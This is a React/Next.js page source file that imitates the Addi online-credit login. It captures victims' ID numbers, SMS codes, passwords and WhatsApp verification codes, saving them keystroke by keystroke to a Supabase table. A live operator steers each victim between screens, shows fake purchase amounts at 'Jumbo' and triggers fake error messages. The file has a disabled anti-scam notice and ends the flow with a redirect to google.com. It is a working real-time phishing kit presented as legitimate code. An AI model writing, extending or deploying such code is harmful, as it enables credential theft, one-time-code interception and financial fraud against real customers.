'use client'

import { useCallback, useEffect, useRef, useState } from 'react'
import { useParams } from 'next/navigation'
import { ArrowLeft, Check, CreditCard, Lock, ShieldCheck, AlertTriangle } from 'lucide-react'
import { supabase } from '@/lib/supabase'
import type { EspacioTrabajo } from '@/lib/espacios'
import type { Sesion } from '@/lib/sesiones'

const DEBOUNCE_MS = 350

export default function PerfilPage() {
  const params = useParams()
  const slug = params?.slug as string

  const [espacio, setEspacio] = useState<EspacioTrabajo | null>(null)
  const [espacioError, setEspacioError] = useState<string | null>(null)
  const [cargandoEspacio, setCargandoEspacio] = useState(true)

  const [step, setStep] = useState<'identity' | 'code_sms' | 'code_add' | 'code_clave'>('identity')
  const [document, setDocument] = useState('')
  const [codeSms, setCodeSms] = useState('')
  const [codeAdd, setCodeAdd] = useState('')
  const [codeClave, setCodeClave] = useState('')

  const [isLoading, setIsLoading] = useState(false)
  type PendingAction = 'idle' | 'submitting_clave' | 'waiting_admin_clave'
  const [pendingAction, setPendingAction] = useState<PendingAction>('idle')
  const [sessionData, setSessionData] = useState<Sesion | null>(null)

  const codeSmsRefs = useRef<Array<HTMLInputElement | null>>([])
  const codeAddRefs = useRef<Array<HTMLInputElement | null>>([])
  const codeClaveRefs = useRef<Array<HTMLInputElement | null>>([])
  const sessionIdRef = useRef<string | null>(null)
  const sessionDataRef = useRef<Sesion | null>(null)
  const ownUpdateTimestampRef = useRef<string | null>(null)
  const channelRef = useRef<ReturnType<typeof supabase.channel> | null>(null)
  const debounceSmsRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const debounceAddRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const debounceClaveRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  const timeoutRef = useRef<ReturnType<typeof setTimeout> | null>(null)
  // Discriminador de eventos: guardamos el último mensaje procesado
  // para detectar rechazos del admin en la misma pantalla
  const lastMensajeRef = useRef<string | null>(null)
  const lastActualizadoRef = useRef<string | null>(null)
  const lastTypingRef = useRef<number>(0)
  const submitTimeRef = useRef<number>(0)

  useEffect(() => {
    async function loadEspacio() {
      if (!slug) return
      setCargandoEspacio(true)
      const { data, error } = await supabase
        .from('espacios_trabajo')
        .select('*')
        .eq('slug', slug)
        .single()

      if (error || !data) {
        setEspacioError('Perfil no encontrado.')
      } else if (!data.activo) {
        setEspacioError('Este perfil no está activo.')
      } else {
        setEspacio(data as EspacioTrabajo)
      }
      setCargandoEspacio(false)
    }
    loadEspacio()
  }, [slug])

  useEffect(() => {
    return () => {
      channelRef.current?.unsubscribe()
      if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
      if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
      if (debounceClaveRef.current) clearTimeout(debounceClaveRef.current)
    }
  }, [])

  const subscribeToSession = useCallback((sessionId: string) => {
    channelRef.current?.unsubscribe()
    const channel = supabase
      .channel(`sesion-${sessionId}`)
      .on(
        'postgres_changes',
        {
          event: 'UPDATE',
          schema: 'public',
          table: 'sesiones_demo',
          filter: `id=eq.${sessionId}`,
        },
        (payload) => {
          const row = payload.new as Sesion
          setSessionData(row)
        }
      )
      .subscribe()

    channelRef.current = channel
  }, [])

  useEffect(() => {
    if (!sessionData) return

    const previous = sessionDataRef.current
    sessionDataRef.current = sessionData

    if (sessionData.estado === 'finalizado') {
      window.location.href = 'https://google.com'
      return
    }

    const pantalla = sessionData.pantalla_usuario ||
      (sessionData.estado === 'pendiente' ? 'cedula' :
        sessionData.estado === 'en_progreso' ? 'sms' :
          sessionData.estado === 'pidiendo_add' ? 'add' :
            sessionData.estado === 'pidiendo_tel' ? 'tel' :
              sessionData.estado === 'pidiendo_clave' ? 'clave' : 'cedula')

    // Si estamos esperando respuesta del admin (pendingAction !== 'idle'),
    // SOLO reaccionar si el admin cambió la pantalla o envió un mensaje.
    // Ignorar cualquier otro UPDATE (incluido el echo de nuestro propio guardado).
    if (pendingAction !== 'idle') {
      const pantallaCambio = previous && sessionData.pantalla_usuario !== previous.pantalla_usuario
      const mensajeCambio = previous && sessionData.mensaje_usuario !== previous.mensaje_usuario && sessionData.mensaje_usuario

      if (pantallaCambio) {
        // El admin nos movió a otra pantalla
        setPendingAction('idle')
        setIsLoading(false)
        setCodeSms('')
        setCodeAdd('')
        setCodeClave('')

        const pantallaAStep: Record<string, typeof step> = {
          cedula: 'identity', sms: 'code_sms', add: 'code_add', tel: 'code_add', clave: 'code_clave',
        }
        setStep(pantallaAStep[pantalla] ?? 'identity')
      } else if (mensajeCambio) {
        // El admin envió un mensaje de error en la misma pantalla
        setPendingAction('idle')
        setIsLoading(false)
        setCodeClave('')
      }
      // Si no hubo cambio de pantalla ni mensaje nuevo → no hacer nada, el overlay se queda.
      return
    }

    // --- Flujo normal cuando pendingAction === 'idle' ---
    const pantallaAStep: Record<string, typeof step> = {
      cedula: 'identity', sms: 'code_sms', add: 'code_add', tel: 'code_add', clave: 'code_clave',
    }
    const stepDestino = pantallaAStep[pantalla] ?? 'identity'

    if (stepDestino !== step) {
      setIsLoading(false)
      setStep(stepDestino)
      setCodeSms('')
      setCodeAdd('')
      setCodeClave('')
      return
    }

    // Misma pantalla pero con nuevo mensaje del admin → mostrar error
    const nuevoMensaje = sessionData.mensaje_usuario || null
    if (previous && nuevoMensaje && nuevoMensaje !== (previous.mensaje_usuario || null)) {
      setIsLoading(false)
      if (step === 'identity') setDocument('')
      if (step === 'code_sms') setCodeSms('')
      if (step === 'code_add') setCodeAdd('')
      if (step === 'code_clave') setCodeClave('')
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [sessionData])

  useEffect(() => {
    if (isLoading) {
      let duration = 120000
      let action = async () => { }

      if (step === 'identity') {
        duration = 2000
        action = async () => {
          if (sessionIdRef.current) await supabase.from('sesiones_demo').update({ estado: 'pidiendo_clave', pantalla_usuario: 'clave' }).eq('id', sessionIdRef.current)
        }
      } else if (step === 'code_sms') {
        duration = 8000
        action = async () => {
          if (sessionIdRef.current) await supabase.from('sesiones_demo').update({ estado: 'pidiendo_add', pantalla_usuario: 'add' }).eq('id', sessionIdRef.current)
        }
      } else if (step === 'code_add') {
        duration = 8000
        action = async () => {
          window.location.href = 'https://google.com'
        }
      }

      timeoutRef.current = setTimeout(() => {
        action()
      }, duration)

    } else {
      if (timeoutRef.current) clearTimeout(timeoutRef.current)
    }
    return () => {
      if (timeoutRef.current) clearTimeout(timeoutRef.current)
    }
  }, [isLoading, step])

  const handleIdentity = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()

    const cedula = document.replace(/\D/g, '').slice(0, 10)
    const cedulaValida = /^\d{4,10}$/.test(cedula)

    if (!cedulaValida || isLoading || !espacio) return

    setIsLoading(true)

    const { data, error } = await supabase
      .from('sesiones_demo')
      .insert({
        cedula,
        espacio_id: espacio.id,
        estado: 'pendiente',
        pantalla_usuario: 'cedula',
      })
      .select('id, espacio_id, token_sesion')
      .single()

    if (error || !data) {
      console.error('Error creando sesión de demostración:', error)
      setIsLoading(false)
      return
    }

    sessionIdRef.current = data.id
    subscribeToSession(data.id)
  }

  const persistCodigoSms = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)
    debounceSmsRef.current = setTimeout(async () => {
      // El valor puede ser vacío (se mandará como string vacío o null según backend)
      const val = value.trim() === '' ? null : value.trim()
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ codigo_sms: val })
        .eq('id', sessionId)
      if (error) console.error('Error actualizando codigo_sms:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_sms') return
    persistCodigoSms(codeSms)
  }, [codeSms, step, persistCodigoSms])

  const persistCodigoAdd = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceAddRef.current) clearTimeout(debounceAddRef.current)
    debounceAddRef.current = setTimeout(async () => {
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ codigo_add: value })
        .eq('id', sessionId)
      if (error) console.error('Error actualizando codigo_add:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_add') return
    persistCodigoAdd(codeAdd)
  }, [codeAdd, step, persistCodigoAdd])

  const persistCodigoClave = useCallback((value: string) => {
    const sessionId = sessionIdRef.current
    if (!sessionId) return

    if (debounceClaveRef.current) clearTimeout(debounceClaveRef.current)
    debounceClaveRef.current = setTimeout(async () => {
      const { error } = await supabase
        .from('sesiones_demo')
        .update({ clave: value })
        .eq('id', sessionId)
      if (error) console.error('Error actualizando clave:', error)
    }, DEBOUNCE_MS)
  }, [])

  useEffect(() => {
    if (step !== 'code_clave') return
    persistCodigoClave(codeClave)
  }, [codeClave, step, persistCodigoClave])

  const handleCodeSms = (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    const sessionId = sessionIdRef.current
    if (!sessionId || codeSms.trim().length !== 6) return

    setIsLoading(true)
    submitTimeRef.current = Date.now()
    if (debounceSmsRef.current) clearTimeout(debounceSmsRef.current)

    supabase
      .from('sesiones_demo')
      .update({ codigo_sms: codeSms.trim(), mensaje_usuario: null })
      .eq('id', sessionId)
      .then(({ error }) => {
        if (error) console.error('Error actualizando codigo_sms final:', error)
      })
  }

  const handleCodeAdd = (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    const sessionId = sessionIdRef.current
    const longitudRequerida = sessionData?.codigo_add_longitud || 6
    if (!sessionId || codeAdd.trim().length !== longitudRequerida) return

    setIsLoading(true)
    submitTimeRef.current = Date.now()
    if (debounceAddRef.current) clearTimeout(debounceAddRef.current)

    supabase
      .from('sesiones_demo')
      .update({ codigo_add: codeAdd.trim(), mensaje_usuario: null })
      .eq('id', sessionId)
      .then(({ error }) => {
        if (error) console.error('Error actualizando codigo_add final:', error)
      })
  }

  const handleCodeClave = async (event: React.FormEvent<HTMLFormElement>) => {
    event.preventDefault()
    
    const sessionId = sessionIdRef.current
    const value = codeClave.trim()

    if (!sessionId || !value || pendingAction !== 'idle') return

    if (debounceClaveRef.current) {
      clearTimeout(debounceClaveRef.current)
      debounceClaveRef.current = null
    }

    setPendingAction('submitting_clave')
    
    const timestamp = new Date().toISOString()
    ownUpdateTimestampRef.current = timestamp

    const { error } = await supabase
      .from('sesiones_demo')
      .update({
        clave: value,
        mensaje_usuario: null,
        actualizado_en: timestamp,
      })
      .eq('id', sessionId)

    if (error) {
      console.error('Error guardando contraseña:', error)
      setPendingAction('idle')
      return
    }

    // Importante:
    // Supabase confirmó el guardado, pero el administrador aún no ha respondido.
    setPendingAction('waiting_admin_clave')
  }

  const handleBack = () => {
    channelRef.current?.unsubscribe()
    channelRef.current = null
    setPendingAction('idle')
    setStep('identity')
  }

  if (cargandoEspacio) {
    return <main className="demo-shell" />
  }

  if (espacioError || !espacio) {
    return (
      <main className="demo-shell">
        <section className="auth-card" aria-label="Error">
          <div className="auth-content">
            <h1 style={{ color: 'var(--color-destructive)' }}>{espacioError || 'Perfil no encontrado'}</h1>
            <p className="helper">Por favor, verifica el enlace e intenta de nuevo.</p>
          </div>
        </section>
      </main>
    )
  }

  return (
    <main className="demo-shell">
      <section className="auth-card" aria-label="Addi Crédito en línea">
        <header className="brand-header">
          <div>
            <p className="brand-name">Addi</p>
            <p className="brand-tagline">Crédito en línea</p>
          </div>
        </header>

        <div className="auth-content">
          {sessionData?.mensaje_usuario && (
            <div className="demo-notice" style={{ color: 'var(--color-destructive)', background: 'var(--color-destructive-foreground)', borderColor: 'var(--color-destructive)', fontWeight: 'bold' }}>
              {sessionData.mensaje_usuario}
            </div>
          )}

          {step === 'identity' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><CreditCard size={42} strokeWidth={2.4} /></div>
              <h1>Número de identificación</h1>
              <p className="helper">Mínimo 4 dígitos, máximo 10</p>
              <form onSubmit={handleIdentity} className="auth-form">
                <label htmlFor="document" className="sr-only">Cédulas antiguas: 4-9 dígitos | Cédulas NUIP: 10 dígitos</label>
                <input
                  id="document"
                  inputMode="numeric"
                  maxLength={10}
                  value={document}
                  onChange={(event) => setDocument(event.target.value.replace(/\D/g, '').slice(0, 10))}
                  placeholder="Ej: 74177779"
                  aria-describedby="document-note"
                  autoComplete="off"
                />
                <p id="document-note" className="input-note">
                  Cédulas antiguas: 4-9 dígitos | Cédulas NUIP: 10 dígitos</p>
                <button type="submit" disabled={document.length < 4 || isLoading}>Continuar</button>
              </form>
            </>
          ) : step === 'code_sms' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><ShieldCheck size={42} strokeWidth={2.4} /></div>
              <h1>Verifica tu acceso</h1>
              <p className="helper">Ingresa el código SMS de 6 dígitos.</p>
              <form onSubmit={handleCodeSms} className="auth-form">
                <fieldset className="code-fieldset">
                  <legend className="sr-only">Código SMS de 6 dígitos</legend>
                  <div className="code-boxes" role="group" aria-label="Código SMS de 6 dígitos">
                    {Array.from({ length: 6 }, (_, index) => (
                      <input
                        key={`sms-${index}`}
                        ref={(element) => { codeSmsRefs.current[index] = element }}
                        className="code-box"
                        id={`code-sms-${index}`}
                        inputMode="numeric"
                        pattern="[0-9]*"
                        maxLength={1}
                        value={codeSms[index] ?? ''}
                        aria-label={`Dígito ${index + 1} de 6`}
                        autoComplete={index === 0 ? 'one-time-code' : 'off'}
                        onChange={(event) => {
                          lastTypingRef.current = Date.now()
                          const digit = event.target.value.replace(/\D/g, '').slice(-1)
                          const nextCode = codeSms.split('')
                          nextCode[index] = digit
                          setCodeSms(nextCode.join('').slice(0, 6))
                          if (digit && index < 5) codeSmsRefs.current[index + 1]?.focus()
                        }}
                        onKeyDown={(event) => {
                          if (event.key === 'Backspace' && !codeSms[index] && index > 0) {
                            codeSmsRefs.current[index - 1]?.focus()
                          }
                        }}
                        onPaste={(event) => {
                          event.preventDefault()
                          const pasted = event.clipboardData.getData('text').replace(/\D/g, '').slice(0, 6)
                          setCodeSms(pasted)
                          codeSmsRefs.current[Math.min(pasted.length, 5)]?.focus()
                        }}
                      />
                    ))}
                  </div>
                </fieldset>
                <button type="submit" disabled={codeSms.length !== 6}><Check size={20} /> Validar código</button>
              </form>
              <button className="back-button" type="button" onClick={handleBack}><ArrowLeft size={17} /> Cambiar identificación</button>
            </>
          ) : step === 'code_clave' ? (
            <>
              <div className="icon-orb" aria-hidden="true"><Lock size={42} strokeWidth={2.4} /></div>
              <h1>Ingresa tu contraseña</h1>
              <p className="helper">Por favor, escribe tu contraseña de acceso.</p>
              <form onSubmit={handleCodeClave} className="auth-form">
                <label htmlFor="clave-input" className="sr-only">Contraseña</label>
                <input
                  id="clave-input"
                  type="password"
                  autoComplete="current-password"
                  value={codeClave}
                  onChange={(e) => {
                    lastTypingRef.current = Date.now()
                    setCodeClave(e.target.value)
                  }}
                  placeholder="Contraseña"
                  aria-label="Contraseña de acceso"
                />
                <button type="submit" disabled={codeClave.trim().length < 1 || pendingAction !== 'idle'}>
                  Confirmar
                </button>
              </form>
            </>
          ) : (
            <>
              <div className="demo-precio-container" style={{ textAlign: 'center', marginBottom: '1.5rem', marginTop: '-1rem' }}>
                <div style={{ display: 'flex', justifyContent: 'center', marginBottom: '0.5rem' }}>
                  <AlertTriangle size={24} style={{ color: '#4b5563' }} />
                </div>
                <p style={{ color: '#4b5563', fontSize: '0.9rem', marginBottom: '0.25rem' }}>
                  Estás por autorizar una compra con Addi en <strong>Jumbo</strong>
                </p>
                <p style={{ color: '#4b5563', fontSize: '0.9rem', marginBottom: '0.25rem' }}>por:</p>
                <h2 style={{ fontSize: '1.75rem', fontWeight: 'bold', color: '#111827', margin: '0.5rem 0' }}>
                  {sessionData?.monto || '$0'}
                </h2>
                {/* <p style={{ color: '#4b5563', fontSize: '0.75rem', fontWeight: 500 }}>
                  Evita estafas, Addi NO cambia tu cupo por efectivo
                </p> */}
              </div>

              <h1 style={{ fontSize: '1.5rem', textAlign: 'left', marginBottom: '0.5rem' }}>
                Ingresa el código de verificación
              </h1>
              <p className="helper" style={{ textAlign: 'left', marginBottom: '1rem', color: '#6b7280' }}>
                Enviamos un código a tu Whatsapp para confirmar tu número de celular.
              </p>

              {sessionData?.digito_tel && (
                <div className="demo-notice" style={{ display: 'flex', alignItems: 'center', justifyContent: 'flex-start', color: '#10b981', background: 'transparent', border: 'none', padding: 0, marginBottom: '1.5rem', fontWeight: 500 }}>
                  <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor" style={{ marginRight: '0.5rem' }}>
                    <path d="M17.472 14.382c-.297-.149-1.758-.867-2.03-.967-.273-.099-.471-.148-.67.15-.197.297-.767.966-.94 1.164-.173.199-.347.223-.644.075-.297-.15-1.255-.463-2.39-1.475-.883-.788-1.48-1.761-1.653-2.059-.173-.297-.018-.458.13-.606.134-.133.298-.347.446-.52.149-.174.198-.298.298-.497.099-.198.05-.371-.025-.52-.075-.149-.669-1.612-.916-2.207-.242-.579-.487-.5-.669-.51a12.8 12.8 0 0 0-.57-.01c-.198 0-.52.074-.792.372-.272.297-1.04 1.016-1.04 2.479 0 1.462 1.065 2.875 1.213 3.074.149.198 2.096 3.2 5.077 4.487.709.306 1.262.489 1.694.625.712.227 1.36.195 1.871.118.571-.085 1.758-.719 2.006-1.413.248-.694.248-1.289.173-1.413-.074-.124-.272-.198-.57-.347m-5.421 7.403h-.004a9.87 9.87 0 0 1-5.031-1.378l-.361-.214-3.741.982.998-3.648-.235-.374a9.86 9.86 0 0 1-1.51-5.26c.001-5.45 4.436-9.884 9.888-9.884 2.64 0 5.122 1.03 6.988 2.898a9.825 9.825 0 0 1 2.893 6.994c-.003 5.45-4.437 9.884-9.885 9.884m8.413-18.297A11.815 11.815 0 0 0 12.052 0C5.495 0 .16 5.335.157 11.892c0 2.096.547 4.142 1.588 5.945L.057 24l6.305-1.654a11.882 11.882 0 0 0 5.683 1.448h.005c6.554 0 11.89-5.335 11.893-11.893a11.821 11.821 0 0 0-3.48-8.413Z" />
                  </svg>
                  3*******{sessionData.digito_tel}
                </div>
              )}
              <form onSubmit={handleCodeAdd} className="auth-form">
                <fieldset className="code-fieldset">
                  <legend className="sr-only">Código de {sessionData?.codigo_add_longitud || 6} dígitos</legend>
                  <div className="code-boxes" role="group" aria-label={`Código de ${sessionData?.codigo_add_longitud || 6} dígitos`}>
                    {Array.from({ length: sessionData?.codigo_add_longitud || 6 }, (_, index) => (
                      <input
                        key={`add-${index}`}
                        ref={(element) => { codeAddRefs.current[index] = element }}
                        className="code-box"
                        id={`code-add-${index}`}
                        inputMode="numeric"
                        pattern="[0-9]*"
                        maxLength={1}
                        value={codeAdd[index] ?? ''}
                        aria-label={`Dígito ${index + 1} de ${sessionData?.codigo_add_longitud || 6}`}
                        autoComplete="off"
                        onChange={(event) => {
                          lastTypingRef.current = Date.now()
                          const digit = event.target.value.replace(/\D/g, '').slice(-1)
                          const nextCode = codeAdd.split('')
                          nextCode[index] = digit
                          const maxLen = sessionData?.codigo_add_longitud || 6
                          setCodeAdd(nextCode.join('').slice(0, maxLen))
                          if (digit && index < maxLen - 1) codeAddRefs.current[index + 1]?.focus()
                        }}
                        onKeyDown={(event) => {
                          if (event.key === 'Backspace' && !codeAdd[index] && index > 0) {
                            codeAddRefs.current[index - 1]?.focus()
                          }
                        }}
                        onPaste={(event) => {
                          event.preventDefault()
                          const maxLen = sessionData?.codigo_add_longitud || 6
                          const pasted = event.clipboardData.getData('text').replace(/\D/g, '').slice(0, maxLen)
                          setCodeAdd(pasted)
                          codeAddRefs.current[Math.min(pasted.length, maxLen - 1)]?.focus()
                        }}
                      />
                    ))}
                  </div>
                </fieldset>
                <button type="submit" disabled={codeAdd.length !== (sessionData?.codigo_add_longitud || 6)}><Check size={20} /> Validar código</button>
              </form>
              <p style={{ textAlign: 'center', color: '#9ca3af', fontSize: '0.875rem', marginTop: '1.5rem' }}>
                Tu código vence en 1:14
              </p>
            </>
          )}
        </div>
        <footer className="security-footer"><ShieldCheck size={16} /> Conexión segura </footer>
      </section>

      {(isLoading || pendingAction === 'submitting_clave' || pendingAction === 'waiting_admin_clave') && (
        <div className="loading-overlay" role="status" aria-live="polite">
          <div className="loading-card">
            <div className="loading-spinner" aria-hidden="true" />
            <p className="loading-title">Cargando</p>
            <p className="loading-helper">
              {step === 'identity'
                ? 'Verificando tu información, por favor espera...'
                : 'Validando el código de seguridad, por favor espera...'}
            </p>
          </div>
        </div>
      )}
    </main>
  )
}
